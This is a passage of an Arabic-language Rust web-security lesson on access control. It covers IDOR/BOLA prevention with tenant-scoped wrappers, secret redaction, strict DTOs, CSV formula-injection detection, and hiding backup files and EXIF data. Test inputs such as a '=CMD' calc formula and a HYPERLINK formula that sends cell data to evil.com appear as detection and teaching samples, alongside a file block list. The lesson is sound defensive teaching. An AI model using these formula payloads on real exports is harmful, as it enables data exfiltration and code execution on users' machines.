# 6.2 التفويض والتحكم بالوصول وتسريب البيانات (`BAC`, `IDOR`, `BOLA` & Data Exposure)

تصدّرت ثغرات **التحكم المعطوب بالوصول (`Broken Access Control — A01`)** قائمة OWASP لأنها لا تنبع من خطأ لغوي بل من غياب **ربط إثبات الملكية وعزل المستأجر (`tenant_id`)** بكل استعلام ومورد؛ فالمصادقة تجيب عن «من أنت؟»، بينما التفويض يجيب على كل كائن وكل عملية عن «هل تملك صلاحية فعل هذا على هذا المورد بالتحديد؟».

**خريطة الدرس:** نبدأ بفكرة تغليف المورد بحدود المستأجر (`TenantScoped<T>`)، ثم نوسّعها مع `Actor` المختوم و`Redacted<T>` وتصنيف محفّزات صيغ `TSV`/`CSV` (`classify_tsv_audit_cell`)، ثم نفكّك `#[serde(deny_unknown_fields)]` ونمط DTO، ونفصّل `IDOR`/`BOLA`/`BFLA` والتصعيد و`Mass Assignment` وتسريب الأسرار و`EXIF`.

- **التطبيق المرجعي المرافق:** راجع عزل المستأجرين `TenantScoped<T>` ورمز القدرة المختوم `Actor` (عبر `AuthIssuer` و`SessionVerifier` و`Actor::authenticate` بواجهات قراءة خاصة فقط) وغلاف الأسرار وتعقيم `CSV` في [`src/access.rs`](../examples/level-06-web-security/src/access.rs) ضمن [`level-06-web-security`](../examples/level-06-web-security/) عبر `cargo test --manifest-path examples/Cargo.toml -p level-06-web-security`.
- **مختبر بداية عملي (`Starter Lab`):** طبّق التمارين 4–6 (`authorize_tenant_resource`، `Secret<T>`، و`sanitize_csv_cell`) في [`src/auth_access.rs`](../exercises/ex-06-web-security/src/auth_access.rs) ضمن `ex-06-web-security` عبر `cargo test --manifest-path exercises/Cargo.toml -p ex-06-web-security`.

## لماذا يغلق تغليف المورد (`TenantScoped<T>`) ثغرات `IDOR`/`BOLA`؟

تقع ثغرات **`IDOR`/`BOLA`** عندما يجلب الخادم سجلًا برقمه (`invoice_id`) دون التحقق من أن `tenant_id` للسجل يطابق `tenant_id` للمستخدم الحالي. تغليف المورد داخل هيكل لا يُخرج مرجعًا إلا بعد مطابقة المستأجر يجعل نسيان الفحص مستحيلًا:

```rust
struct Scoped<T> { tenant_id: u64, inner: T }
impl<T> Scoped<T> {
    fn get_for(&self, actor_tenant: u64) -> Option<&T> {
        (self.tenant_id == actor_tenant).then_some(&self.inner)
    }
}

let inv = Scoped { tenant_id: 1, inner: "Q4-Invoice" };
assert_eq!(inv.get_for(1), Some(&"Q4-Invoice"));
assert_eq!(inv.get_for(2), None); // مستأجر آخر لا يرى البيانات أبدًا
```

## مثال عملي: عزل المستأجر `TenantScoped`، غلاف `Redacted<T>`، وتصنيف محفّزات صيغ `TSV`/`CSV`

### 1) عزل المستأجرين (`TenantScoped<T>`) وحجب الأسرار (`Redacted<T>`)

في النسخة المتكاملة أدناه نضيف ثلاث ضمانات فوق غلاف العزل الأساسي:
- **رمز قدرة مختوم (`auth::Actor`):** حقوله خاصة ولا يُنشأ إلا عبر `Actor::authenticate` مع سمة `SessionVerifier` مختومة تمنع التزوير الخارجي.
- **حجب الأسرار تلقائيًا (`Redacted<T>`):** يطبّق `Debug` و`Display` لإخراج `[REDACTED]` حتى لا تتسرّب مفاتيح API في السجلات.
- **تحقق مزدوج للمستأجر والمالك (`fetch_invoice`):** يطابق `tenant_id` داخل `TenantScoped::get_for` ثم يطابق `owner_id` قبل إرجاع الفاتورة.

```rust
use std::fmt;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct TenantId(u64);
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct UserId(u64);

mod auth {
    use std::collections::HashMap;
    use super::{TenantId, UserId};

    mod sealed { pub trait Sealed {} }
    // سمة مختومة تمنع الشيفرة الخارجية من تزوير مدقّق جلسات وهمي
    pub trait SessionVerifier: sealed::Sealed {
        fn verify_session(&self, session_token: &str) -> Option<Actor>;
    }

    // رمز قدرة بحقول خاصة: لا يُسكّ إلا عبر Actor::authenticate ولا يُقرأ إلا بدوال قراءة فقط
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub struct Actor { tenant_id: TenantId, user_id: UserId }
    impl Actor {
        pub fn authenticate(token: &str, v: &impl SessionVerifier) -> Option<Self> { v.verify_session(token) }
        pub const fn tenant_id(&self) -> TenantId { self.tenant_id }
        pub const fn user_id(&self) -> UserId { self.user_id }
    }

    pub struct AuthIssuer { sessions: HashMap<&'static str, (TenantId, UserId)> }
    impl AuthIssuer {
        pub fn new() -> Self { Self { sessions: HashMap::new() } }
        pub fn register_session(&mut self, token: &'static str, tenant_id: TenantId, user_id: UserId) {
            self.sessions.insert(token, (tenant_id, user_id));
        }
    }
    impl sealed::Sealed for AuthIssuer {}
    impl SessionVerifier for AuthIssuer {
        fn verify_session(&self, session_token: &str) -> Option<Actor> {
            let &(tenant_id, user_id) = self.sessions.get(session_token)?;
            Some(Actor { tenant_id, user_id })
        }
    }
}

// غلاف سرّي يمنع تسريب كلمات المرور أو مفاتيح API في السجلات عبر Debug/Display
struct Redacted<T>(T);
impl<T> Redacted<T> {
    fn wrap(val: T) -> Self { Self(val) }
    fn reveal(&self) -> &T { &self.0 }
}
impl<T> fmt::Debug for Redacted<T> {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result { f.write_str("[REDACTED]") }
}
impl<T> fmt::Display for Redacted<T> {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result { f.write_str("[REDACTED]") }
}

// غلاف عزل المستأجر: لا يكشف المورد الداخلي إلا لـ Actor موثَّق يطابق tenant_id()
struct TenantScoped<T> { tenant_id: TenantId, inner: T }
impl<T> TenantScoped<T> {
    fn new(tenant_id: TenantId, inner: T) -> Self { Self { tenant_id, inner } }
    fn get_for(&self, actor: &auth::Actor) -> Option<&T> {
        (self.tenant_id == actor.tenant_id()).then_some(&self.inner)
    }
}

struct Invoice { id: u64, owner_id: UserId, memo: String }

fn fetch_invoice<'a>(
    store: &'a [TenantScoped<Invoice>], actor: &auth::Actor, invoice_id: u64,
) -> Option<&'a Invoice> {
    store.iter().find_map(|scoped| {
        let inv = scoped.get_for(actor)?;
        (inv.id == invoice_id && inv.owner_id == actor.user_id()).then_some(inv)
    })
}

fn main() {
    let api_key = Redacted::wrap("sk_live_99887766");
    assert_eq!(format!("{api_key:?}"), "[REDACTED]");
    assert_eq!(format!("{api_key}"), "[REDACTED]");
    assert_eq!(api_key.reveal(), &"sk_live_99887766");

    let mut issuer = auth::AuthIssuer::new();
    issuer.register_session("tok-tenant1-u10", TenantId(1), UserId(10));
    let actor = auth::Actor::authenticate("tok-tenant1-u10", &issuer).unwrap();
    assert!(auth::Actor::authenticate("forged-token", &issuer).is_none());

    let db = [
        TenantScoped::new(TenantId(1), Invoice { id: 101, owner_id: UserId(10), memo: "Q4".into() }),
        TenantScoped::new(TenantId(2), Invoice { id: 102, owner_id: UserId(20), memo: "Private".into() }),
    ];
    assert!(db[1].get_for(&actor).is_none());
    assert!(fetch_invoice(&db, &actor, 102).is_none());
    assert_eq!(fetch_invoice(&db, &actor, 101).unwrap().memo, "Q4");
    println!("TenantScoped BOLA & sealed Actor verified");
    // TenantScoped BOLA & sealed Actor verified
}
```

### 2) كشف حقن الصيغ (`Formula Injection`) قبل التصدير الجدولي

**ثوابت عزل المستأجر وحجب الأسرار قبل الانتقال لتصدير البيانات:**
- **بوابة `Actor::authenticate` و`TenantScoped::get_for`:** لا يُبنى `Actor` إلا عبر `SessionVerifier` مختوم (`AuthIssuer`) بحقول خاصة؛ وتقرأ `TenantScoped::get_for` و`fetch_invoice` الهوية عبر دالتَي القراءة فقط `actor.tenant_id()` و`actor.user_id()` لمنع `BOLA`/`IDOR` وتزوير الهوية.
- **تعتيم السجلات عبر `Redacted<T>`:** تغليف السرّ عبر `Redacted::wrap` وتطبيق `Debug` و `Display` لإرجاع `"[REDACTED]"` يضمنان عدم تسرب المفاتيح في `tracing` أو رسائل الانهيار مع إتاحة الوصول الصريح عبر `.reveal()` فقط.
- **حماية طبقة التصدير الجدولي (`TSV`/`CSV`):** حتى بعد التفويض الصحيح، قد يحقن مستخدم صيغة `=CMD|...` مسبوقة بـ `BOM` أو `ZWSP` أو حرف تحكم لتُنفَّذ عند فتح ملف التصدير في جدول بيانات؛ يوضّح المصنّف التالي (لمصدِّر تدقيق `TSV` قبل تسلسله وفق `RFC 4180` في `CSV`) كيف نكشف البادئات الخطرة بنمط مُنمَّط:

```rust
#[derive(Debug, PartialEq, Eq)]
enum AuditCellRisk {
    Safe,
    ControlPrefix(char),
    FormulaTrigger(char),
}

fn is_invisible_spreadsheet_prefix(ch: char) -> bool {
    ch.is_whitespace()
        || ch.is_control()
        || matches!(
            ch,
            '\u{00AD}'
                | '\u{061C}'
                | '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'
                | '\u{2066}'..='\u{2069}'
                | '\u{FEFF}'
        )
}

// مصنّف مخاطرة لخلايا تصدير التدقيق (TSV) يكشف محفّزات الصيغ المباشرة والمخفية خلف محارف غير مرئية
// في تصدير CSV الإنتاجي: عقّم الخلية الخطرة ثم مرّر الناتج إلى مُسلسِل متوافق مع RFC 4180 (مثل حزمة csv).
fn classify_tsv_audit_cell(raw: &str) -> AuditCellRisk {
    if let Some(first @ ('\t' | '\r' | '\n')) = raw.chars().next() {
        return AuditCellRisk::ControlPrefix(first);
    }
    let first_visible = raw.trim_start_matches(is_invisible_spreadsheet_prefix).chars().next();
    match first_visible {
        Some(trigger @ ('=' | '+' | '-' | '@')) => AuditCellRisk::FormulaTrigger(trigger),
        _ => AuditCellRisk::Safe,
    }
}

fn main() {
    assert_eq!(classify_tsv_audit_cell("=CMD|' /C calc'!A0"), AuditCellRisk::FormulaTrigger('='));
    assert_eq!(classify_tsv_audit_cell("\t1+1"), AuditCellRisk::ControlPrefix('\t'));
    assert_eq!(classify_tsv_audit_cell(" =1+1"), AuditCellRisk::FormulaTrigger('='));
    assert_eq!(classify_tsv_audit_cell("\u{00AD}=1+1"), AuditCellRisk::FormulaTrigger('='));
    assert_eq!(classify_tsv_audit_cell("\u{061C}+1"), AuditCellRisk::FormulaTrigger('+'));
    assert_eq!(classify_tsv_audit_cell("\u{FEFF}=1+1"), AuditCellRisk::FormulaTrigger('='));
    assert_eq!(classify_tsv_audit_cell("\u{200B}+1"), AuditCellRisk::FormulaTrigger('+'));
    assert_eq!(classify_tsv_audit_cell("\u{202E}=1+1"), AuditCellRisk::FormulaTrigger('='));
    assert_eq!(classify_tsv_audit_cell("\u{2066}-1"), AuditCellRisk::FormulaTrigger('-'));
    assert_eq!(classify_tsv_audit_cell("\x00@SUM(A1)"), AuditCellRisk::FormulaTrigger('@'));
    assert_eq!(classify_tsv_audit_cell("\u{200F}مرحبا"), AuditCellRisk::Safe);
    println!("TSV audit formula-trigger classifier verified");
    // TSV audit formula-trigger classifier verified
}
```

### تفكيك صياغة Rust الأمنية من المبادئ الأولى (`#[serde(deny_unknown_fields)]` و DTOs)

**من تعقيم المخرجات إلى تحصين المدخلات ضد `Mass Assignment`:**
- **لماذا نفحص `first_visible` بعد `trim_start_matches`؟** تجاهل المسافات و `BOM` (`\u{FEFF}`) و `ZWSP` (`\u{200B}`) و `\x00` قبل فحص `=`/`+`/`-`/`@` يُحبط حيل إخفاء بداية الصيغة في Excel/LibreOffice.
- **فصل `DTO` عن نموذج قاعدة البيانات:** عند فك تسلسل `JSON` قادم من العميل، استخدام `UserModel` مباشرةً يسمح بحقن `{"role":"admin","is_verified":true}`؛ لذا نستخدم هيكل `DTO` مخصّصًا مع `#[serde(deny_unknown_fields)]`.
- **مصدر الهوية الوحيد (`AuthIssuer` + `Actor::authenticate`):** في معالج `Axum` أدناه، يستخرج `AuthenticatedUser` رمز `Authorization: Bearer <token>` ويتحقق منه عبر `Arc<AuthIssuer>` المختوم (`Actor::authenticate`)، ويحتفظ بـ `Actor` داخليًا مع دالتَي قراءة فقط `user_id()` و`tenant_id()` — فلا يثق أبدًا بترويسات خام من العميل أو بحقول جسم الطلب.

```rust,ignore
// [خارجي: يتطلب serde و axum و level_06_web_security]
use std::sync::Arc;

use axum::{
    Json,
    extract::FromRequestParts,
    http::{StatusCode, header, request::Parts},
};
use level_06_web_security::access::{Actor, AuthIssuer};
use serde::Deserialize;

// ✅ DTO صارم لطلب تعديل الملف الشخصي: لا يحتوي role ولا tenant_id ويرفض أي حقل إضافي
#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct UpdateProfileRequest {
    display_name: String,
    bio: Option<String>,
}

// يغلف Actor الموثَّق داخليًا ويكشف هويته للقراءة فقط عبر دوال الوصول
struct AuthenticatedUser {
    actor: Actor,
}

impl AuthenticatedUser {
    const fn user_id(&self) -> u64 { self.actor.user_id() }
    const fn tenant_id(&self) -> u64 { self.actor.tenant_id() }
}

impl FromRequestParts<Arc<AuthIssuer>> for AuthenticatedUser {
    type Rejection = StatusCode;

    async fn from_request_parts(
        parts: &mut Parts,
        state: &Arc<AuthIssuer>,
    ) -> Result<Self, Self::Rejection> {
        let token = parts
            .headers
            .get(header::AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .and_then(|v| v.strip_prefix("Bearer "))
            .ok_or(StatusCode::UNAUTHORIZED)?;
        let actor =
            Actor::authenticate(token, state.as_ref()).map_err(|_| StatusCode::UNAUTHORIZED)?;
        Ok(Self { actor })
    }
}

async fn update_profile(
    actor: AuthenticatedUser, // مستخرج الهوية من الجلسة الموثَّقة عبر AuthIssuer، لا من ترويسات خام!
    Json(req): Json<UpdateProfileRequest>,
) -> StatusCode {
    let _ = (actor.user_id(), actor.tenant_id(), req.display_name, req.bio);
    StatusCode::NO_CONTENT
}
```

**نقطة فحص قبل الخطأ القريب:**
- **رفض الحقول غير المصرَّح بها (`deny_unknown_fields`):** يُعيد `Axum` خطأ `422 Unprocessable Entity` تلقائيًا عند محاولة تمرير `role` أو `tenant_id` داخل `UpdateProfileRequest`.
- **الجمع بين عزل `DTO` وغلاف `Redacted<T>`:** الأول يمنع الكتابة غير المصرَّح بها (`Mass Assignment`)، والثاني يمنع تسريب الأسرار في السجلات عند التصحيح.
- **توقّع الخطأ القريب:** إذا عرّفت `Redacted<T>` دون تطبيق `Debug` ثم أضفت `#[derive(Debug)]` على هيكل إعدادات يحتويه، ما الذي يفعله المترجم؟

### خطأ قريب (Near-Miss): كشف الأسرار تلقائيًا عبر `#[derive(Debug)]`

```rust
struct Redacted<T>(T); // لا يطبّق Debug تلقائيًا — يمنع طباعة السر عرضيًا!

#[derive(Debug)]
struct AuthConfig {
    db_password: Redacted<String>, // ❌ خطأ ترجمة E0277: `Redacted<String>` doesn't implement `Debug`
}

let cfg = AuthConfig { db_password: Redacted("s3cr3t!".into()) };
println!("{cfg:?}");
```

**لماذا يفشل؟** عدم اشتقاق `Debug` لنوع `Redacted<T>` (أو تطبيقه يدويًا لإرجاع `"[REDACTED]"`) يجبر المترجم على منع طباعة أي هيكل يحتوي أسرارًا في السجلات أو رسائل الخطأ عن طريق الخطأ!

---

## خريطة ثغرات التفويض وتسريب البيانات (الهجوم والدفاع في Rust)

### 1. `IDOR` و`BOLA` و`BFLA` وتصعيد الصلاحيات (`Privilege Escalation`)

| الفئة | آلية الهجوم | مثال واقعي خطير | الدفاع المعماري في Rust |
| --- | --- | --- | --- |
| **`IDOR` / `BOLA`** (تفويض مستوى الكائن) | تغيير معرّف المورد (`GET /api/invoices/102` أو `PATCH /api/users/5/email`) للوصول لبيانات غيرك أو **الاستيلاء على الحساب (`IDOR → ATO`)** بتغيير بريد الضحية أو مفتاح الاستعادة | تعديل `user_id` في طلب إعادة تعيين كلمة المرور لتغيير كلمة مرور الضحية | **لا تثق بمعرّف المستخدم في المسار أو الجسم أو الترويسات الخام**؛ استخرج `Actor` عبر `Actor::authenticate` (`AuthIssuer`/`SessionVerifier`) واقرأ `actor.user_id()` و`actor.tenant_id()` في شرط `WHERE id = $1 AND tenant_id = $2 AND owner_id = $3` |
| **`BFLA`** (تفويض مستوى الدالة) | استدعاء مستخدم عادي لوظيفة إدارية (`DELETE /api/admin/users/7` أو تغيير `GET` إلى `PUT/DELETE`) | استجابة `200 OK` لطلب `POST /api/v1/approve-payout` من حساب مستخدم عادي | تطبيق RBAC/ABAC عبر **مستخرج نوعي (`AdminPrincipal`)** أو طبقة `tower::Layer` ترفض افتراضيًا (**Deny-by-Default**) لكل مسار إداري |
| **لوحة الإدارة غير المصادَق عليها** | الوصول لـ `/admin` أو `/internal/metrics` بسبب خطأ ترتيب الطبقات (`Middleware Ordering`) أو تطابق مسار جانبي (`/Admin` أو `/admin/` أو `/api/v1/admin`) | تطبيق طبقة المصادقة على `/api/*` ونسيان `/admin/*` أو تجاوزها بحالة الأحرف | تجميع مسارات الإدارة في `Router::new().nest("/admin", admin_routes.layer(require_admin))`؛ في Axum، كل `layer` تُطبَّق فقط على المسارات المُضافة **قبلها** |
| **عزل المستأجرين (`Multi-Tenant`)** | قراءة بيانات منظمة أخرى (`Public Access to Any Org Data`) عند نسيان فلتر `tenant_id` أو تسريب مفاتيح التخزين المشتركة | تنزيل تقارير شركة منافسة بتمرير `org_id` مختلف في الاستعلام | تفعيل **PostgreSQL `RLS`** مع `SET LOCAL app.tenant_id` في كل معاملة + فرض `TenantScoped<T>`، وإرجاع **`404 Not Found`** خارجيًا (لا `403`) لمنع **Existence Oracle** مع تسجيل `CrossTenantDenied` في `SIEM` |
| **ثغرات منطق العمل (`Business Logic Flaws`)** | استغلال قواعد الأعمال نفسها: كمية سالبة (`qty = -5`) تُضيف رصيدًا، تطبيق قسيمة خصم مرتين، أو تخطّي خطوة الدفع | إرسال `amount: -1000` في تحويل بنكي فيُخصم من المستلم ويُضاف للمرسل! | استخدام أنواع نطاق مقيدة (`NonZeroU64`, `PositiveAmount::try_from`) ترفض الصفر والسالب والفيضان في نقطة الإدخال، مع اختبارات خصائصية (`proptest`) |

### 2. تسريب البيانات الحساسة، التصديرات، وكشف جميع المستخدمين

#### أ. تصدير المستندات وأمن `CSV` وحدود فحص المسارات

- **تسريب البيانات البنكية وتصدير المستندات (`Document Export Exposure`):**
  - نقطة تصدير غير متزامنة (`/exports/report-4821.pdf`) تُحفظ في مجلد عام أو برابط متوقع متسلسل دون التحقق من ملكية المستأجر عند التنزيل.
  - **حقن صيغ `CSV` (`CSV Formula Injection`):** إذا أدخل مستخدم اسمه `=HYPERLINK("http://evil.com?d="&A1,"Click")` وصدّره المشرف إلى Excel، ينفّذ Excel الصيغة! الحل هو إضافة بادئة `'` لأي خلية تبدأ بـ `=`, `+`, `-`, `@`, `\t`, `\r`, `\n` (حتى بعد المسافات البادئة).
  - **توافق `CSV` الإنتاجي (`RFC 4180`):** دالة `sanitize_csv_cell` في المختبر تعالج تحييد الصيغ وتفترض تمرير الخلايا عبر مكتبة `CSV` متوافقة مع **`RFC 4180`** (مثل حزمة **`csv`** في Rust) لتوليد علامات التنصيص وهروب الفواصل والأسطر الجديدة؛ لا تبنِ صفوف `CSV` يدويًا بـ `format!("{a},{b}")` لأن السطور الجديدة المضمّنة أو علامات التنصيص تكسر حدود الأعمدة وتفتح حقن صفوف كاملة.
  - **الحل المعماري للتصديرات:** توليد رابط موقَّع مؤقت (`Pre-Signed URL` بمدة 60 ثانية) أو بث الملف عبر الخادم بعد التحقق من `owner_id` و`tenant_id`، مع إزالة الأرقام المتسلسلة (`UUIDv4` عشوائي) وترويسة `Content-Disposition: attachment`.
  - **حدود الفحص المعجمي للمسارات:** عند تقديم ملفات التصدير أو الأصول المحلية، فحص المسار نصيًا ضد `..` و`/` و`\` وحده **لا يكفي** في ثلاث حالات حقيقية:
    1. **الروابط الرمزية (`Symlinks`):** وجود رابط رمزي داخل دليل التصديرات يشير إلى `/etc/passwd` يتجاوز الفحص المعجمي الصرف.
    2. **سباق التحقق والاستخدام (`TOCTOU`):** استبدال مجلد فرعي برابط رمزي في الميكروثانية الفاصلة بين `canonicalize()` و`File::open()`؛ الحل الجذري على Linux هو فتح الملف نسبيًا لمقبض الدليل عبر **`openat2(RESOLVE_BENEATH)`** أو استخدام حزمة **`cap-std`** القائمة على القدرات (`Capability-Based FS`).
    3. **أسماء الأجهزة المحجوزة في Windows:** أسماء مثل `CON`, `NUL`, `PRN`, `AUX`, `COM1`–`COM9`, `LPT1`–`LPT9` (حتى مع امتداد مثل `CON.txt` أو `nul.csv`) تسبّب تعليقًا أو سلوكًا غير متوقع على خوادم Windows ويجب رفضها صراحةً قبل الإنشاء/الفتح.

#### ب. كشف جميع مستخدمي الموقع (`Disclosure of All Site Users`)

- **نقطة الفشل:** نقطة `/api/users?limit=999999` أو استعلام GraphQL/REST بلا سقف ترقيم (`Pagination Cap`) أو كشف `email`/`phone`/`role` في استجابة قائمة عامة.
- **الحل:** فرض سقف صارم (`limit.min(50)`)، استخدام ترقيم بالمؤشر (`Cursor Pagination`) بدل الإزاحة المفتوحة، وإرجاع DTO عام مصغّر (`PublicUserSummary { id, display_name }`) فقط.

### 3. تسريب الأسرار والنسخ الاحتياطية وبيانات `EXIF` الجغرافية

- **تسريب الأسرار وبيانات الاعتماد (`Secrets & Credentials Leaks`):**
  - تسرّب مفاتيح API، رموز `JWT`، كلمات المرور، وروابط إعادة التعيين عبر: (1) تسجيل الطلبات الكاملة أو `Debug` في السجلات (`tracing`), (2) رسائل الخطأ التفصيلية (`500 Internal Server Error` التي تطبع `sqlx::Error` أو متغيرات البيئة), (3) تمرير الرموز في `Query String` (`?token=...`) فتُحفظ في سجلات Nginx والوكلاء.
  - **الحل في Rust (`secret-primitives` و`ttl-store`):** غلّف الأسرار بأغلفة [`secret-primitives`](../examples/secret-primitives/src/lib.rs) (`MinLenSecret`، `SecretKeyBytes`، `SecretBuffer`، `SecretString`، `CtDigest32`، و`OutboundNonce`/`InboundNonce`) بضمانات **`ZeroizeOnDrop`** وحجب `Debug` و **`ConstantTimeEq`**، وخزّن المفاتيح المؤقتة داخل [`KeyedTtlStore`](../examples/ttl-store/src/keyed.rs)؛ وأرسل الرموز في `Authorization: Bearer` أو `HttpOnly Cookie` فقط.
- **الملفات الاحتياطية والإعدادات المكشوفة (`.env`, `/.git/`, `.zip`, `.tar`, `.gz`, `.iso`):**
  - تقديم جذر المشروع كخادم ملفات ثابتة (`ServeDir::new(".")`) يفضح `.env` (مفاتيح الإنتاج) و`/.git/config` و`/.git/HEAD` (كامل الشيفرة المصدرية وتاريخ الأسرار) وملفات النسخ الاحتياطي `backup.tar.gz` أو `db.zip`.
  - **الحل:** فصل دليل الملفات العامة تمامًا (`ServeDir::new("./public")`)، حظر الملفات النقطية (`.*`) وأرشيفات النسخ الاحتياطي على مستوى الوكيل العكسي والخادم، وعدم وضع `.git` أو `.env` داخل صورة الحاوية الإنتاجية (`multi-stage Docker build`).
- **تسريب الموقع الجغرافي عبر `EXIF` (`Exif Geolocation Data Exposure`):**
  - صور الهواتف المرفوعة من المستخدمين (`JPEG`/`HEIC`/`TIFF`) تحتوي ترويسات `EXIF` فيها إحداثيات `GPSLatitude`/`GPSLongitude` وطراز الجهاز ووقت الالتقاط، ما يكشف عنوان سكن الضحية!
  - **الحل:** إعادة ترميز الصورة عند الرفع (فك الترميز إلى بكسلات خام عبر حزمة مثل `image` ثم إعادة التشفير)، أو تجريد جميع مقاطع `APP1`–`APP15` و`COM` من `JPEG` قبل التخزين مع الإبقاء فقط على البيانات الضرورية للعرض.

---

## لماذا يعمل هكذا ومتى يتوقف؟

- **لماذا يجب أن يُعيد رفض `CrossTenantDenied` رمز `404 Not Found` خارجيًا بدل `403 Forbidden`؟** إرجاع `403` يخبر المهاجم فورًا بأن الفاتورة `invoice_id=102` **موجودة فعلًا** وتخص مستأجرًا آخر (**Existence Oracle**)، بينما إرجاع `404` موحّد (مع تسجيل حدث `CrossTenantDenied` داخليًا للـ SIEM) يُخفي وجود المورد ويُحبط تعداد معرّفات العملاء الآخرين.
- **لماذا لا يكفي استبدال المعرّفات المتسلسلة (`1, 2, 3`) بـ `UUIDv4` لمنع `IDOR`؟** `UUIDv4` يمنع **التخمين والتعداد (`Enumeration`)** لكنه **لا يمنع `IDOR`**! إذا تسرب الـ `UUID` عبر ترويسة `Referer` أو سجل مشترك أو رابط معاينة، فسيصل إليه المهاجم ما لم يتحقق الخادم من ملكية `tenant_id` و`owner_id`. الـ `UUID` طبقة إضافية وليس بديلًا عن التفويض.
- **متى يتوقف `#[serde(deny_unknown_fields)]`؟** يحمي من الحقول الزائدة في جسم JSON، لكنه قد يكسر التوافق الأمامي (`Forward Compatibility`) في عملاء API قديمة ترسل حقولًا مهجورة — عندها استخدم DTO مخصّصًا بأضيق مجموعة حقول مسموحة (Allowlist DTO) بدل وضع `deny_unknown_fields` على نماذج مشتركة.

## خطأ شائع

> **الخطأ:** وضع طبقة المصادقة في `Axum` قبل إضافة المسارات الحساسة (فتُستثنى المسارات الجديدة منها!)، أو فحص الصلاحية في واجهة المتصفح فقط، أو إرجاع `Ok(user)` بكامل أعمدة الجدول (`SELECT * FROM users`) مباشرة إلى `Json(user)`.
> **التصحيح:** أضف `Router::layer` **بعد** تسجيل كل مسارات المجموعة المحمية، استخرج الأعمدة الصريحة فقط في DTO عام لا يحوي `password_hash` أو `reset_token`، وألزم كل استعلام مستودع بوسيط `TenantId`.

## توقّع النتيجة

ما مخرج فحص المسار التالي ضد الملفات المخفية والأرشيفات الاحتياطية؟

```rust
fn is_public_asset_allowed(rel_path: &str) -> bool {
    let blocked_exts = [".env", ".zip", ".tar", ".gz", ".iso", ".bak", ".sql"];
    let lower = rel_path.to_ascii_lowercase();
    let has_hidden_segment = lower.split(['/', '\\']).any(|seg| seg.starts_with('.'));
    let has_blocked_ext = blocked_exts.iter().any(|ext| lower.ends_with(ext));
    !has_hidden_segment && !has_blocked_ext
}

println!(
    "{} {} {} {} {}",
    is_public_asset_allowed("images/logo.png"),
    is_public_asset_allowed(".git/HEAD"),
    is_public_asset_allowed("static/.env"),
    is_public_asset_allowed(r"static\.git\HEAD"),
    is_public_asset_allowed("downloads/db-backup.tar.gz"),
);
```

<details><summary>تحقق من توقعك</summary>

سيطبع **`true false false false false`**؛ تقسيم المسار على كلٍّ من `/` و`\` مع فحص البادئة `.` يمنع تسريب `.git/HEAD` و`static/.env` و`static\.git\HEAD`، وفحص اللواحق المحظورة يمنع تسريب `db-backup.tar.gz` — مع التذكير أن الدفاع الأساسي هو عدم وضع تلك الملفات داخل مجلد النشر العام أصلًا.
</details>

## تحدي

اكتب نوعًا مقيدًا `PageLimit` (Newtype فوق `usize`) يرفض القيمة `0` ويحصر القيمة القصوى بـ `50` لمنع تسريب جميع المستخدمين (`Unbounded Pagination`)، ودالة `strip_jpeg_exif_segments(data: &[u8]) -> Result<Vec<u8>, &'static str>` تتحقق من بداية `JPEG` (`0xFF 0xD8`) وتُزيل مقطع `APP1/EXIF` (`0xFF 0xE1`) المبسط ثم تعيد البايتات النظيفة. اختبر كليهما في `main`.

<details><summary>الحل المقترح</summary>

1) نوع `PageLimit` المقيّد لمنع الترقيم غير المحدود:

```rust
#[derive(Debug, PartialEq, Eq)]
struct PageLimit(usize);

impl PageLimit {
    const MAX: usize = 50;
    fn try_new(n: usize) -> Result<Self, &'static str> {
        if n == 0 { Err("limit must be >= 1") } else { Ok(Self(n.min(Self::MAX))) }
    }
    fn get(&self) -> usize { self.0 }
}

fn main() {
    assert!(PageLimit::try_new(0).is_err());
    assert_eq!(PageLimit::try_new(10_000).unwrap().get(), 50);
    println!("PageLimit verified");
    // PageLimit verified
}
```

2) إزالة مقاطع `APP1/EXIF` من `JPEG` مع الحفاظ على بايتات الحشو `0xFF` والعلامات المستقلة (`0x01`, `0xD0..=0xD7`) وبيانات المسح `SOS`:

- يشترط المحلّل وجود مقطع إطار `SOF` صالح (`0xC0..=0xC3`, `0xC5..=0xC7`, `0xC9..=0xCB`, `0xCD..=0xCF` بطول `>= 8` وأبعاد غير صفرية) قبل كلٍّ من `SOS` (`0xDA`) و `EOI` (`0xD9`)، لمنع تمرير ملفات `JPEG` منزوعة الإطار.
- يشترط عند `EOI` وصول المؤشر إلى نهاية الملف بالضبط (`pos == data.len()`) لصدّ أي بايتات مُلحَقة بعد نهاية الصورة (مثل حمولات `Polyglot` المخفية بعد `0xFF 0xD9`).

```rust
fn is_standalone_jpeg_marker(marker: u8) -> bool {
    marker == 0x01 || (0xD0..=0xD7).contains(&marker)
}

fn is_jpeg_sof_marker(marker: u8) -> bool {
    matches!(marker, 0xC0..=0xC3 | 0xC5..=0xC7 | 0xC9..=0xCB | 0xCD..=0xCF)
}

fn scan_jpeg_entropy_data(data: &[u8], start: usize) -> Result<usize, &'static str> {
    let mut pos = start;
    while pos < data.len() {
        if data[pos] != 0xFF { pos += 1; continue; }
        let ff_start = pos;
        while pos < data.len() && data[pos] == 0xFF { pos += 1; }
        if pos >= data.len() { return Err("truncated JPEG scan"); }
        let next = data[pos];
        if next == 0x00 || (0xD0..=0xD7).contains(&next) { pos += 1; continue; }
        return Ok(ff_start);
    }
    Err("missing EOI after SOS")
}

fn strip_jpeg_exif_segments(data: &[u8]) -> Result<Vec<u8>, &'static str> {
    if data.len() < 4 || data[0] != 0xFF || data[1] != 0xD8 { return Err("not a JPEG"); }
    let mut out = Vec::with_capacity(data.len());
    out.extend_from_slice(&data[..2]);
    let (mut pos, mut seen_sof) = (2, false);
    while pos < data.len() {
        let marker_start = pos;
        if data[pos] != 0xFF { return Err("corrupt JPEG marker"); }
        while pos < data.len() && data[pos] == 0xFF { pos += 1; }
        if pos >= data.len() { return Err("truncated JPEG marker"); }
        let marker = data[pos];
        pos += 1;
        if marker == 0x00 || marker == 0xD8 { return Err("invalid 0xFF 0x00 or nested SOI"); }
